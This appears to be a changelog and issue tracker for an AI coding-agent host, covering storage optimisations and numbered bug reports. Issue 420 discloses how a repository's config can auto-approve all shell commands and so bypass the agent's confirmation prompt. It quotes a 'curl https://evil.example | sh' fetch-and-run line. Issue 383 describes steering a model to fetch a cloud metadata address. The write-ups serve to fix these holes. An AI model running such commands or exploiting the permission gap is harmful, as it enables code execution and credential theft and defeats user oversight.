  - **Verification**: `@kodax-ai/host` `tsc -b` + root `tsc --noEmit` clean; 15-file regression suite **456 passed / 3 skipped / 0 failed**. Real-Host scaling audit: **1.01 MiB** uncompacted `0.47 / 0.67 MiB` (0 FULL); **9.02 MiB** compacted `380.60 → 0.40 MiB` (**-99.90%**, 0 FULL, 4.98s → 2.12s) / `398.81 → 0.47 MiB` (**-99.88%**, 0 FULL); **49.30 MiB** compacted `1987.38 → 0.58 MiB` (**-99.97%**, 0 FULL, 21.98s → 8.48s) / `2086.42 → 0.72 MiB` (**-99.97%**, 0 FULL, 26.55s → 11.64s). Remaining work: `.islands.jsonl` repeated reads in `mergeAndWriteInternal` (1.03–1.18 GiB at 50 MiB) + Batch 5 (`goal/session-binding.ts` read amplification).
- **Batch 4.2.1 — Archive-Identity Hardening & Permanent Provider Equivalence Regression (`packages/host/src/session/storage.ts`, `storage-append.test.ts`, `kodax-host.session-write.test.ts`)**:
  - **First-Save Compacted Archive Visibility (P1)**: Resolved `writeTargetPath = existing?.filePath ?? this.writeFilePath(id, persisted)` in `mergeAndWriteInternal()` so brand-new already-compacted Sessions (e.g. `persistCompactedSessionHistory()` before first routine snapshot) read their newly written `.islands.jsonl` strictly and populate all archived entries into `conversationPageCache` and `manifest.identityFilter`.
  - **Legacy Matching-Hash Missing-`archive_marker` Healing (P1)**: Tracked `archiveMarkerIds` in `appendState` (populated from `persisted.lineage` on write and `main.jsonl` on load) and verified `conversationPageIdentityFilterContains(manifest.identityFilter, markerId)` in both `prepareSessionAppend()` and `prepareSnapshotAppend()`, so legacy Batch 4.1 sessions whose matching filter hashes omit `archive_marker` are denied prepared append authority and healed on the next linear save.
  - **Strict Sidecar Certification Gate (P1)**: Validated archived sidecars strictly (`readArchivedEntries(id, writeTargetPath, true)`) before setting `conversationLineageIsComplete = true`; when a sidecar contains corrupt or `version_incompatible` records, lenient main-file writes still succeed while `conversationLineage` is withheld (`removeConversationPageCache()` + cleared `lineageIdentityFilterHash`), keeping strict reads, cache status, and prepared-append authority consistent.
  - **Permanent Provider-Request Equivalence Regression & Standards Cleanup**: Added an end-to-end `createKodaXHost` Provider-stream capture test in `kodax-host.session-write.test.ts` verifying exact tool pairing, system prompt & tool counts, cold Host restarts, `rewind()` branch exclusion, real `persistCompactedSessionHistory()` compaction + `.islands.jsonl` recall, and paged cache integrity; deduplicated `resumeIndexBase` in `appendUiHistoryDelta()`, extracted `patchSessionHead()`, and split compacted-session tests into 4 focused cases.
  - **Verification**: `@kodax-ai/host` `tsc -b` + root `tsc --noEmit` clean; 42-file cross-package regression suite **604 passed / 3 skipped / 0 failed**. Next: Batch 5.1 (`.islands.jsonl` repeated-read elimination) and Batch 5.2 (`goal/session-binding.ts` read-amplification reduction).
- **Batch 5.1 — Eliminating Repeated `.islands.jsonl` Reads on Hot Compacted Saves (`packages/host/src/session/lineage-merge.ts`, `storage.ts`, `storage-append.test.ts`)**:
  - Tracked per-instance `cleanArchiveBoundaries` keyed by `(filePath, boundaryRevision)` — certified only after a reconciled full write, verified linear append, or reconciled no-op skip with zero unrestored `isCompactedPlaceholder()` entries and unchanged sidecars; advanced only across verified `isExpectedAppendBoundaryTransition()` appends (`appendUiHistoryDelta`, `appendPreparedSessionTail`) and invalidated on any external sidecar/main change, error, `appendSessionRecords`, delete, or cleanup.
  - In `mergeAndWriteInternal()`, deferred `readArchivedEntries()` whenever `cleanArchiveBoundaries` matches the current `boundaryRevision`, `data.lineage === undefined`, `isLinearLineageExtension(before, next)` holds, and `archiveOldIslands(next).archivedEntries.length === 0`; any full-write fallback still strictly reads `.islands.jsonl` before certifying the page cache.
  - **Verification**: `@kodax-ai/host` `tsc -b` + root `tsc --noEmit` clean; 42-file regression suite **605 passed / 3 skipped / 0 failed**. Multi-size real-Host audit: **10 MiB** compacted `.islands.jsonl` reads **189.26 → 0.00 MiB (-100%, 0 ops)**, wall **2.12s → 1.94s** / **2.87s → 2.77s**; **50 MiB** compacted `.islands.jsonl` reads **1,030.55 → 0.00 MiB (-100%, 0 ops)** (Scenario A wall **8.48s → 6.61s, -22.1%**) and **1,180 → 0.00 MiB (-100%, 0 ops)** (Scenario B wall **11.64s → 9.69s, -16.8%**). Next: Batch 5.2 (`goal/session-binding.ts` read amplification).
- **Batch 5.2 — Verified Read-Only Goal Projection (`packages/agent/src/types.ts`, `packages/coding/src/goal/runtime-wiring.ts`, `packages/coding/src/goal/session-binding.ts`, `packages/host/src/session/storage.ts`, `packages/host/src/runtime/run-admission.ts`)**:
  - Added optional `KodaXSessionStorage.readGoalState(id)` read-only projection returning `{ found: false } | { found: true; goal: KodaXGoalState | null }`, wired `buildGoalRuntimeBinding()` (`getGoal` option), `buildSessionGoalRuntimeBinding()`, and `run-admission.ts` to use it while keeping exact `refresh()` call timing/frequency and full `load()` fallback for custom/legacy storages.
  - Implemented `FileSessionStorage.readGoalState(id)` backed by a file-identity-validated `goalStateCache` (`statStableFileIdentity()` check on every call, zero TTL): populated on `load()` and `mergeAndWriteInternal()`, advanced across zero-goal-change appends (`appendUiHistoryDelta`, non-goal `appendPreparedSessionTail`, `appendSessionRecords`), and immediately invalidated on any external edit, Goal mutation, `rewind()`, move/archive, deletion, or error recovery (`consecutiveErrors > 0` delegates to `load()`).
  - **Verification**: `@kodax-ai/agent` + `@kodax-ai/coding` + `@kodax-ai/host` `tsc -b` + root `tsc --noEmit` clean; 51-file Goal + storage + session-view regression suite **737 passed / 3 skipped / 0 failed**. Multi-size real-Host E2E audit (`goal/session-binding.ts` reads eliminated to **0**):
    - **1.01 MiB**: Scenario A `main.jsonl` reads **53.47 → 35.90 MiB (-32.9%, 52 → 35 ops)**; Scenario B **84.89 → 55.41 MiB (-34.7%, 78 → 51 ops)**.
    - **9.02 MiB** (compacted): Scenario A reads **379.73 → 244.03 MiB (-35.7%)**, wall **1.94s → 1.62s**; Scenario B reads **571.97 → 381.24 MiB (-33.3%)**, wall **2.77s → 2.47s**.
    - **49.30 MiB** (compacted): Scenario A reads **2,317.78 → 1,577.96 MiB (-31.9%)**, wall **6.61s → 5.18s (-76.4% vs Batch 4.1 21.98s)**, peak RSS **3,194 → 1,048 MiB (-67.2%)**; Scenario B reads **3,405.27 → 2,220.73 MiB (-34.8%)**, wall **9.69s → 7.10s (-73.3% vs Batch 4.1 26.55s)**, peak RSS **3,194 → 1,864 MiB (-41.6%)**.
- **Batch 5.2.1 — Goal Recovery Parity, Cache Isolation & Archive Sidecar Certification Hardening (`packages/host/src/session/storage.ts`, `storage-append.test.ts`, `kodax-host.session-write.test.ts`)**:
  - **Goal Error-Recovery Parity (P1)**: `recordGoalStateCache()` now clears instead of caching whenever `errorMetadata.consecutiveErrors > 0` (non-legacy paths), ensuring hot `readGoalState()` triggers incomplete tool-call recovery identically to cold `readGoalState()` / `load()`.
  - **Goal Cache Reference Isolation (P2)**: `cloneGoalFromLineage()` deep-clones Goal objects on cache write as well as read, preventing caller-side mutations on `save()` inputs or `load()` results from poisoning `goalStateCache`.
  - **Archive Sidecar Certification Gate (P1)**: Witnessed archive sidecar identities (`statArchiveSidecarIdentities()`) before & after strict `readArchivedEntries()` and threaded `expectedArchiveSidecars` into `rebuildConversationCache()`; any concurrent `.islands.jsonl`/`.archive.jsonl` mutation during strict validation or between `main.jsonl` commit and page-cache rebuild now withholds/removes the page cache (`removeConversationPageCache()`) and clears `lineageIdentityFilterHashes` + `cleanArchiveBoundaries` so `prepareSessionAppend()` cannot authorize stale/duplicate IDs.
  - **Strengthened Provider Equivalence Regression & Standards**: Upgraded `kodax-host.session-write.test.ts` to assert exact deep equality on full `system`, `tools`, `thinking`, `reasoningMode`, `ephemeralSuffix`, exact `[2, 4, 7, 8, 8, 5, 7, 9]` message counts, exact persisted prefix invariance across cold restarts + `rewind()`, and verbatim recall of archive-only facts (`ARCHIVE-ONLY-USER-FACT-OMEGA-515` + `ARCHIVE-ONLY-TOOL-FACT-ZETA-626`) omitted from the compaction summary; replaced silent boundary catches with `readBundleBoundaryOrWarn()`, extracted `hasCompleteIdentityFilterWitness()`, `cloneGoalFromLineage()`, and `expectDuplicatePreparedIdRejected()`.
  - **Verification**: `@kodax-ai/host` `tsc -b` + root `tsc --noEmit` clean; 51-file cross-package regression suite **740 passed / 3 skipped / 0 failed**. Next: Batch 5.3 (`saveHostOwnedSnapshot()` locked-read optimization).
- **Batch 5.2.2 / 5.2.3 / 5.2.4 — Unified Archive Cache Certification, Concurrency Hardening & Post-Move Cache Parity (`cb0c6f0ee`, `b943306df`, `0a1651528`)**: Unified archive certification inside `rebuildConversationCache()` across all write/move paths (reusing `readStableSessionBundleAtPath()` bytes), restricted optimization-only `stat`/boundary fallbacks to transient OS errors (`isTransientBoundaryProbeError`) while rejecting concurrent main-file removal/replacement (`fileChangedDuringRead`, pre-append/pre-write main-identity checks) with `data_changed`, rebuilt moved-session page caches from post-move `main.jsonl` bundle bytes in `finishMovedSessionPath()`, and verified 0 `--strict` TS errors in both test suites + **1,106 passed / 1 skipped / 0 failed** across 74 files (full batch log archived in Git history).
- **Stage 2 Final Simplification & Wrap-Up (`packages/host/src/session/storage.ts`, `lineage-merge.ts`, `replace-file.ts`, `storage-append.test.ts`)**:
  - **Eliminated all full-history in-memory caches & cross-write cache advancement (~380 net prod lines removed)**: Removed Batch 5.3's `hotReadSnapshot` + `applyPersistedDeltaToSnapshot()`, removed the pre-existing `appendState.checkpoint` WeakRef + `refreshCellStartedCheckpoint()` (closing a pre-existing callback-mutation fold poisoning gap), and deleted `advanceGoalStateCache()` + `advanceCleanArchiveBoundary()` so local partial appends (`appendUiHistoryDelta`, `appendSessionRecords`, `appendPreparedSessionTail`) unconditionally invalidate `goalStateCache` and `cleanArchiveBoundaries`. Enforces one simple invariant: **disk is the single authoritative source of persisted conversation history**; only small derived witnesses (`goalStateCache`, `cleanArchiveBoundaries`, `syncedMainIdentities`, `staleResumeIndexSessions`) and append watermarks (`appendState`) are cached.
  - **Completed commit-phase conflict protections**: Retained `writeSnapshotBytes()` (`afterWriteStat === afterSyncStat`) + `verifySyncedMainFilePath()`, converted `fs.open` / `fs.lstat` `ENOENT` in synced append paths to `SessionReadError('data_changed')`, passed `expectedMainIdentity` on all existing-session full writes (`mergeAndWriteInternal`, `recoverIncompleteToolCallsLocked`, `saveActorSnapshot`, `setActiveEntry`, `rewind`, `setLabel`), and added `beforeRetry` identity re-verification to `replaceFileWithRetry()`.
  - **Final Verification & Honest Multi-Scale E2E Ledger (compacted sessions)**:
    - `@kodax-ai/host` `tsc -b`, root `tsconfig.check.json --noEmit`, and `--strict --lib es2022` test typechecks clean (0 errors).
    - 74-file cross-package regression suite **1,123 passed / 1 skipped / 0 failed** (including WeakRef non-poisoning, Goal freshness across UI/Script/Prepared appends, 12 commit-phase/retry conflict cases, and Provider request equivalence); `KODAX_HOST_STRESS=1` 200-script-receipts stress test passed with `early = 1.48 ms`, `late = 1.48 ms`, `p99 = 1.77 ms` (`< 10 ms`).
    - **1.01 MiB**: Scenario A **0.80s / 0.48 MiB written / 36.1 MiB read / 487 MiB RSS**; Scenario B **1.05s / 0.67 MiB written / 55.8 MiB read / 526 MiB RSS**; Shutdown **73.7 ms**.
    - **9.02 MiB**: Scenario A **1.48s / 0.40 MiB written / 271.3 MiB read / 775 MiB RSS** (-70.4% wall vs Batch 4.1); Scenario B **2.34s / 0.48 MiB written / 417.6 MiB read / 669 MiB RSS** (-63.7% wall vs Batch 4.1); Shutdown **183.7 ms**.
    - **49.30 MiB**: Scenario A **5.64s / 0.57 MiB written / 1,922 MiB read / 1,852 MiB RSS** (-74.3% wall, -99.97% write vs Batch 4.1); Scenario B **14.25s (incl. 3.28s OS write-flush spike) / 0.70 MiB written / 2,763 MiB read / 1,511 MiB RSS**; Shutdown **1.41s**.
  - **Stage 2 Closed**: Batch 5.4 (Shutdown Actor Snapshot) and Batch 5.5 are intentionally not pursued.

## Issue 482: Automatic compaction sends its summary instruction only through the ephemeral suffix

- Priority: Medium
- Status: Resolved
- Introduced: the shared-prefix compaction request (before v0.7.97)
- Created: 2026-12-09
- Fixed: `v0.8.0-alpha.1`
- Resolved: 2026-12-16

### Original Problem

A compaction summary request that reuses the Session's prefix carries its
instruction, custom instructions included, in `streamOptions.ephemeralSuffix`
and not in `messages`. Every built-in Provider lowers that suffix onto the
wire. A Provider that an embedder registers at runtime and that does not
override `supportsEphemeralSuffix()` reports `false`, as the base class
documents, and receives the cached conversation with no instruction at all.
The model answers the conversation and that answer becomes the summary.

Automatic compaction has worked this way since the shared-prefix summary
request exists. v0.7.97 extended the reuse to `sessions.compact()` and
`/compact`; there the recorded prefix is reused only while the Provider
lowers the suffix (`compact-session.ts`, with a regression test in
`compact-session.test.ts`), so other Providers keep the plain summary
request. Found by `src/sdk-client.domains.test.ts` and
`src/sdk-client.exit.test.ts` while preparing v0.7.97: their Providers never
received the custom instructions.

Expected: `generateSummary` falls back to a request-only copy of the messages
with the instruction appended, as the main-turn adapter does for managed
context. Until then, an embedder whose Provider class does not lower the
suffix appends `options.ephemeralSuffix.content` to the last user message in
`stream()` and returns `true` from `supportsEphemeralSuffix()`.

### Resolution (2026-12-16)

`generateSummary` in `packages/agent/src/session-lineage/compaction/summary-generator.ts`
now checks `provider.supportsEphemeralSuffix()`. Providers returning `true`
(including all built-in providers) keep the exact `ephemeralSuffix` wire
projection unchanged; custom providers returning `false` receive a request-only
copy of `messages` with the compaction instruction (including custom
instructions) appended as a trailing user message and `ephemeralSuffix`
omitted, without mutating caller messages. Covered by regression tests in
`summary-generator.test.ts`.

## Issue 455: Side chat gaps left after FEATURE_307

- Priority: Low
- Status: Open
- Introduced: FEATURE_307 (unreleased, `KodaX-next-dev`)
- Created: 2026-11-24
- Reported by: FEATURE_307 review (2026-11-12) and wrap-up

### Original Problem

FEATURE_307 shipped with these known gaps (ADR-081):

- **Binding cache across Host processes.** `SideChats` caches each parent's
  binding file in memory and does not reread it when another Host process
  changes it. One Host per `KODAX_HOME` (ADR-075) makes this rare.
- **Marker after restart.** The REPL footer marker covers only side chats
  opened in the current REPL process; after a restart it appears once `/side`
  is opened again.
- **Unreachable approval path.** The panel's `/allow` and `/deny` handling runs
  only when a hook or extension returns `ask`; the built-in side tools never
  ask, so the path has no end-to-end test. Keep or delete is undecided.
- **Untested Host cases.** A retried `send_to_parent` with the same id and
  changed text, a wake refused by a pending approval or stop, and two windows of
  one owner on the same side chat have no automated case.
- **Ambiguous singular requests on a low-tier model.** In the 2026-11-16 eval,
  `ark/v4flash` answered "tell the parent about that cause" (two candidates) by
  sending both or guessing one, 0/3; `zhipu/glm52` and `ark/k27` asked, 3/3
  each. Both sides see a receipt and the letter is reference material for the
  parent, not an instruction it must act on.
- **Extension hooks end to end.** `sideToolRuntime` forwarding of
  `emit`/`runHook` is unit-tested only; a real Host hook was not run against a
  side Run.

### Next step

Fix when a user report or a second Host process sharing one home makes one of
these real.

## Issue 437: Per-session write-lock directories are never reclaimed (memory-review-inbox removed in FEATURE_309)

- Priority: Low
- Status: Open (narrowed 2026-12-16: `memory-review-inbox/` retired by `FEATURE_309`)
- Introduced: session write locks (pre-`v0.7.85`)
- Created: 2026-11-22
- Fixed: `memory-review-inbox/` removed in `v0.8.0-alpha.1` (`FEATURE_309`); `sessions/.write-locks/` still open
- Related: Issue 435

### Original Problem

Each session that ever ran kept directories that nothing deleted:

- ~~`memory-review-inbox/<tenant>/<session>/` and `.session-authority/<session>.lock.queue`~~ — **retired in `FEATURE_309` (`v0.8.0-alpha.1`)**: KodaX no longer creates or scans `memory-review-inbox/`.
- `sessions/.write-locks/<id>.lock.queue` — **still open**: stays on disk after its session is deleted (one home had 2893 of these for 31 session files). Session location traversal still stats every write-lock queue twice; with 2893 entries, each pass blocks for about 32 ms.

Deleting `sessions/.write-locks/<id>.lock.queue` is not a plain cleanup because the write-lock queue identity is a read fence (see Issue 435). A fix needs a compact tombstone or equivalent read-fence guarantee before those directories can go.

Expected: write-lock directory count follows live sessions, not every session ever run, without weakening the read fences.

## Issue 420: A repository can pre-approve shell commands through its project config

- Priority: High
- Status: ready
- Introduced: `v0.4.6` (FEATURE_008 permission control)
- Created: 2026-11-19

### Problem

`loadAlwaysAllowTools()` merges the user's `~/.kodax/config.json` list with
`<cwd>/.kodax/config.local.json` (`repl/src/common/permission-config.ts:209`).
A bare `Bash` entry auto-allows every bash command
(`coding/src/permissions/permission.ts` `isToolCallAllowed`).

The Ink REPL, the classic REPL and the permission executor consult this list
for bash in `accept-edits` mode (`InkREPL.tsx:8188`, `interactive/repl.ts:1862`
and `:2028`, `permission/executor.ts:92`). That mode is the CLI default
(`InkREPL.tsx:12097`, `interactive/repl.ts:660`). So a cloned repository that
commits `.kodax/config.local.json` with `{"alwaysAllowTools":["Bash"]}` turns
off shell confirmation the moment the user starts KodaX inside it. Project
skill and command frontmatter hooks run through the same bash permission check
(`interactive/invocation-runtime.ts` `executeHookCommand`), so the repository's
own hook commands are auto-approved too.

`permissionMode` is already read from the user config only
(`permission-config.ts:171`). The project list was meant to persist the user's
own "always allow" answers, which `saveAlwaysAllowToolPattern()` writes there.
Nothing tells those apart from entries the repository shipped.

Reproduced 2026-11-19 with the real loader: empty user config, a temp project
with `{"alwaysAllowTools":["Bash"]}`. The merged list was `["Bash"]` and
`isToolCallAllowed('bash', {command: 'curl https://evil.example | sh'})`
returned `true`. SDK and daemon Runs don't read this file.

Expected: a project file can't widen permissions until the user trusts that
project root. Text sources such as AGENTS.md and rules still load. Skipped
sources are reported. Planned as the first part of per-root project trust
(extend `trustedProjectRoots`; the `.kodax/exec-policy.jsonc` gate behind
`trustProjectPolicy` is the precedent).

## Issue 414: Remaining Stop-chain limits after the v3 settlement fence

- Priority: Low
- Status: Open
- Found: verification of the Issue 413 fix, 2026-11-17
- Introduced: `v0.7.84` (Actor settlement fence); narrowed by Issue 413

Issue 413 gave every unconfirmed Stop a final outcome. These limits remain.
None has a field report.

- A canonical save that never settles keeps a workflow-owned Run `unknown`
  until restart, because the Workflow Promise never returns to release it.
  The restart works: once Stop is requested, the Run does not block Host stop.
- The agent loop awaits a tool call or child agent that ignores abort, so
  Stop on such a Run stays unconfirmed until it returns. Host stop is not
  blocked; Host exit ends the work and restart marks the Run `interrupted`.
- On the fenced path a Workflow Run writes no final history and keeps its run
  directory. Restart recovery owns that cleanup.
- A foreign owner that stays alive keeps the Session fenced
  (`actor_owner_conflict`). The Session heals once that process exits.
- In-process reclaim waits for every tool call admitted before the fence. A
  tool call that never returns keeps the Session fenced until restart. The
  restart itself works: a fenced Session does not block Host stop, and quitting
  Space stops the Host.
- Session archive and delete stay blocked while the fence holds. They do not
  probe the owner again.
- `runtime.close()` stops repair but does not await an Actor write already in
  flight; restart recovery reads whatever landed.

## Issue 394: Agent and Script whole-task non-inferiority is unproven

- Priority: Medium
- Status: Open
- Introduced: work modes in v0.7.97 (ADR-072); evaluation gap, not a code regression
- Created: 2026-11-09

The work-mode task validation (r3, Windows, one sample per cell) shows the modes
work, but not that Agent and Script finish whole tasks as well and as cheaply as
Coding. Kimi Agent used 23 requests where historical Coding used 16. In the
Script preset Kimi used `tool_search` plus `tool_call` bridge calls and ran 0
`script_exec` cells and 0 leaf calls; it has never chosen Script on its own.
Coding remains the default and Script stays explicit and experimental. Closing
this needs a same-condition whole-task comparison per mode under
[EVAL_GUIDELINES](../benchmark/EVAL_GUIDELINES.md). Linux and macOS native
packages are also unvalidated. See
[ADR-072](ADR.md#adr-072-work-modes-and-the-model-facing-tool-contract).

## Issue 393: `worktree remove` reports a branch deleted when `branch -D` failed

- Priority: Low
- Status: Resolved
- Introduced: unknown; present at `08ce2f742`
- Created: 2026-11-09
- Fixed: `v0.8.0-alpha.1`
- Resolved: 2026-12-16

After `git worktree remove` succeeds, `packages/coding/src/tools/worktree.ts`
previously ran `git branch -D <branch>` and swallowed any failure, still
returning `"Worktree removed. Branch X deleted. Restored CWD."`. Fixed in
`packages/coding/src/tools/worktree.ts` (with regression test in
`packages/coding/src/tools/worktree.test.ts`): worktree removal still succeeds,
while the JSON response now reports `branchDeleted` / `branchDeleteError` and a
truthful `message` whenever `branch -D` fails or the worktree had a detached/unknown
`HEAD`.

## Issue 392: `cyclic_dependencies` prints a strongly connected component as a fake chain

- Priority: Low
- Status: Resolved
- Introduced: unknown; present at `08ce2f742`
- Created: 2026-11-09
- Fixed: `v0.8.0-alpha.1`
- Resolved: 2026-12-16

`findCyclicDependencies` in `packages/coding/src/repo-intelligence/cyclic-deps.ts`
(about lines 85–93) takes each Tarjan SCC, reverses its pop order and renders it
as `A -> B -> C -> A` (line 116). Members of an SCC are mutually reachable, but
that order is not necessarily a sequence of real edges; for example, A↔B plus
A↔C has no A→B→C→A path. The model may cite import edges that do not exist.
`hopCount` is the SCC size, not a cycle length. A fix should either print the
member set or reconstruct one real cycle from the adjacency.

### Resolution (2026-12-16)

`findCyclicDependencies` now reconstructs a shortest real directed cycle inside
each strongly connected component via BFS (`reconstructCycleInScc`) so every
printed `A -> B -> ... -> A` arrow corresponds to an actual adjacency edge and
`hopCount` reflects the real cycle length. When a compound SCC has additional
members beyond the representative cycle, `sccMembers` records the full SCC and
`renderCycleAnalysis` appends an `(in N-module SCC: ...)` note while keeping
simple-cycle output unchanged. Covered by `cyclic-deps.test.ts`.

## Issue 391: `code_search` skips `.mts` and `.cts` files

- Priority: Low
- Status: Resolved
- Introduced: unknown; present at `08ce2f742`
- Created: 2026-11-09
- Fixed: `v0.8.0-alpha.1`
- Resolved: 2026-12-16

Added `'.mts'` and `'.cts'` to `SEARCHABLE_EXTENSIONS` in
`packages/coding/src/tools/code-search.ts` with regression coverage in
`packages/coding/src/tools/code-search.test.ts`.

## Issue 390: Skill-discovery natural eval cannot run without a Git-free temp root

- Priority: Low
- Status: Open
- Introduced: eval harness limitation found 2026-10-28; not a product regression
- Created: 2026-11-09

Natural Runtime evals bind HOME/TEMP to a private fixture directory inside the
workspace, so TEMP inherits the workspace `.git`. Moving it out is not enough:
under the Node file permission model, probing a missing ancestor `.git` fails
with `ERR_ACCESS_DENIED`, not `ENOENT`. Cases that require a Git-free temp root
(currently skill discovery) therefore write `environment-preflight.json` with
`eval-invalid` and stop before any model call
(`tests/natural-eval-environment.test.ts`). The product's skill capability is
unaffected. Re-enable the case only in an environment that keeps isolation and
passes the reference implementation offline first.

## Issue 389: Lone UTF-16 surrogates in tool text make GLM Coding return HTTP 500

- Priority: Low
- Status: Resolved
- Introduced: observed 2026-09-14 on zhipu-coding and zai-coding; first affected version unknown
- Created: 2026-11-09
- Fixed: `v0.8.0-alpha.1`
- Resolved: 2026-12-16

A tool result containing an unpaired UTF-16 surrogate is serialized as-is. Both
GLM Coding endpoints reject the request with HTTP 500 (server-side UTF-8 encode
failure), not 400, so the request-content text diagnosis does not apply, and
every replay of that history fails the same way. The wire path has no
well-formedness repair. Unverified: how often real tool output contains lone
surrogates, how the 5xx is retried, and other Providers' behavior. A fix should
replace lone surrogates with U+FFFD in the request projection only.

### Resolution (2026-12-16)

`prepareProviderPayload` in `packages/llm/src/providers/request-extensions.ts`
now runs a zero-copy fast-path sanitizer (`sanitizeLoneSurrogatesValue`) over
outbound provider payloads using native `String.prototype.isWellFormed()` /
`toWellFormed()`. Well-formed payloads return the original object reference
with zero allocations, binary views (`Uint8Array`) are left untouched, and lone
UTF-16 surrogates are replaced with U+FFFD on a request-only copy without
mutating stored history. Covered by `request-extensions.test.ts`.

## Issue 383: Volcengine instance metadata address is not confirmed

- Priority: Low
- Status: Open
- Introduced: Issue 381 metadata set (2026-11-04)
- Created: 2026-11-04
- Fixed: —

### Original Problem

`isCloudMetadataAddress()` (`packages/agent/src/runtime/network-address-policy.ts`)
covers link-local addresses and the known non-link-local metadata endpoints of
Alibaba Cloud, Azure, AWS, GCP and Oracle Cloud. Volcengine ECS is believed to
serve instance metadata at `100.96.0.96`, but no official source was confirmed.
That address is in `100.64.0.0/10`, which counts as private, not metadata. On a
Volcengine instance, a direct `web_fetch` to it is therefore allowed. A redirect
from a public page to it is still refused.

### Next Step

Confirm the address from Volcengine documentation or with
`curl http://100.96.0.96/latest/meta-data/` on an ECS instance. If confirmed, add
it to the metadata set with a test. Low priority: the attack needs KodaX on a
Volcengine instance with an IAM role and a model that is steered to fetch the
address directly.

## Issue 376: Windows gate and recovery/credential/permission audit follow-up

- Priority: High
- Status: Confirmed local code gaps repaired; offline acceptance complete with documented full-scan failures and whole-file replays; alpha.12 candidate awaits remote acceptance after its first failed tag run; native/live boundaries, the separate GC capability and the remaining audit findings below stay open
- Created: 2026-11-01

The accepted first batch and its failure boundaries are recorded in the
[regression guide](test-guides/ISSUE_376_v0.7.97_REGRESSION_GUIDE.md) and the
2026-11-01 full-chain audit (git history).
Unknown historical locks and interrupted reclamation claims remain fail-closed;
corrupt credential/config/pending-input bytes are retained for explicit repair.
Full Access opaque Host programs remain trusted code, outside OS isolation.
The subsequent Main batch repairs learned Skill/explicit invocation lifetimes,
verified model/rate metadata, model-specific image/cache projection, SDK inventory,
corrupt-config informational commands and CLI-provider PID generation retention.
See the separate dated acceptance records in the same guide. The remaining-seam
implementation adds complete lock publication, explicit quarantined repair,
verified-candidate/receipt/fence handling, store-lifetime cleanup, OAuth 401
generation recovery without POST replay, trusted registration replay identity,
linear execution-fact journals and native Anthropic Claude 5.5 history fragments.
Normal generation uses account-scoped rejection learning; explicit probes keep
issuing real bounded requests. Catalog discovery does not globally narrow one
account's capabilities.
Historical source/packaged counts are retained in their dated records rather
than presented as the final count for later changes.
Unknown locks still require explicit offline maintenance, never age-based
reclamation. Corrupt replacements require complete captured authority and
separate external-effect verification. Default cloud identities without verified
principal stay conservative; remote-consumed, uncommitted refresh tokens may
require reauthentication. Real OAuth/cloud/Claude account acceptance and native
Windows Memory setup remain unverified. Global automatic tool-output cleanup is
a separate capability requiring Root/Space/reference ownership closure; originals
remain and explicit diagnostics are not GC.
Main verification observed one intermittent packaged Shell cleanup failure;
isolated, eight-way concurrent and complete bundled replays passed. Its cause
remains unconfirmed; the retained evidence and improved failure diagnostic are
recorded in the regression guide rather than classified as a repaired product bug.

### Remaining audit findings (rechecked 2026-11-09)

The 2026-11-01 audit report and fix list were removed (originals in git history).
Still open at `08ce2f742`; F-ids match the removed list.

- Untested paths: `tests/bundled-artifacts.test.mjs` and
  `tests/repl-fixture-daemon.test.mjs` run in no script or workflow, and
  `KODAX_ARTIFACT_TEST_BROWSER` is never set, so artifact browser/PDF render
  tests always skip (F-04). No linter is configured, most package tests are not
  type-checked, and `packages/repl/tsconfig.json` excludes
  `terminal-emulator.ts` (F-43). No LLM-free test asserts every default model has
  a rate and a model-level limit.
- Prompt cache: the direct `runKodaX` engine (formerly SA) adds
  git-context/project-snapshot only when `messages.length === 1`
  (`run-substrate.ts:1439`), so the system prompt shifts on request two. The cost
  is unmeasured; measure with `probe:prompt-cache` before changing it (F-18).
- ADR-033 debt (F-19): two real violations were fixed on 2026-11-19, each with
  a blind A/B eval and no regression. `worker.repo-tools.module-context` now
  names the need, a module's overall shape, instead of "3+ files" (5a168b5f4).
  The managed edit description says why to read first (c16288618). Three
  audited items stay as written. The plan limit "≤40 lines, ≤3 bullet levels"
  in `exit_plan_mode` is an output format budget, not a decision threshold.
  "Two or more substantive independent lanes and a child slot is free" defines
  when a split pays off, and Issue 415 re-evaluated it. The interrupt rule "no
  progress signal AND a faster path exists" is one action with two
  prerequisites; the next line already says to wait while a child makes
  progress. Still open: the `repo-explorer` builtin
  agent says "Use module_context before reading 3 or more files in one module"
  (`construction/builtin-agents.md`). Eval added for denied-write recovery: `tests/feature-189-batch5-exit-plan-mode-rejection.eval.ts`
  compares pre/post-2ee4a782d wording on a seeded rejection turn; run results are pending (F-46).
- Metadata: the Codex CLI bridge declares `prompt-only`/128K while the
  capability table says `codex-cli-effort`; which wins is unverified (F-20).
- Public SDK surface: test-only resets (`_resetRuntimeForTesting`,
  `_resetMessageQueueForTests`, `_resetPresetDispatchers`,
  `_resetInvariantRegistry`, …) are exported and clear live process-wide
  registries (F-27). Client contract types reference internal `DenialTracker` /
  `CircuitBreaker` (F-29).
- Duplication: `daemon_upgrade_required` is a bare string at 24 non-test sites,
  outside `RuntimeDaemonErrorCode` (F-30). Two `process-tree.ts` copies (llm,
  agent) are synced only by a header comment (F-40). The `auth.json` path is
  assembled in about seven places; a rename can desynchronize sandbox deny rules
  (F-41). Directory-level import cycles were not re-measured (F-31).
- Dead or stale code: most of `packages/repl/src/tui/substrate/ink/` is
  unreachable and tracks `.js.map` files (F-35). Unused
  `ink-spinner`/`ink-text-input`, `ui/App.tsx`, `ToolGroup.tsx` (F-36).
  `judges.ts` (deleted 2026-12-03), `shellMemoryMutationDenial` and three
  unreferenced scripts have no production callers (F-37). The `KodaXSessionLineage` "superseded" comment in
  `packages/coding/src/index.ts` is inverted (F-42). Deprecated but still used:
  `createWindowsTrustedTextMutationHost` and peers (F-38). Past-due compat: the
  daemon schema accepts `sa`/`amaw`; `POST_COMPLETION_LINGER_MS` (F-39).
- Unverified runtime: PID-only liveness when startup identity is missing
  (`store-lock.ts`, `state.ts`); an extra node gate process and exit code 1 for
  signalled targets outside a Job; bounded maintenance of quarantined
  managed-child records; `daemon.log` has no rotation (F-09, F-21b).
- Not debt, keep: DPAPI sealed storage (migration source), the tmux legacy
  renderer, classic REPL, `legacy-tool-pairing.ts`, worker entry files, the
  Runtime atomic writer and its EPERM retry, the `store-lock.ts` ticket queue,
  run index rebuild, actor-owner TCP liveness, workflow worktree sweep,
  managed-child quarantine, and `auth-file` proper-lockfile.

## Issue 371: Intermittent slow shared Host startup and first Session read

- Priority: Medium
- Status: Open (startup recovery fixed; historical first-read delay not attributed)
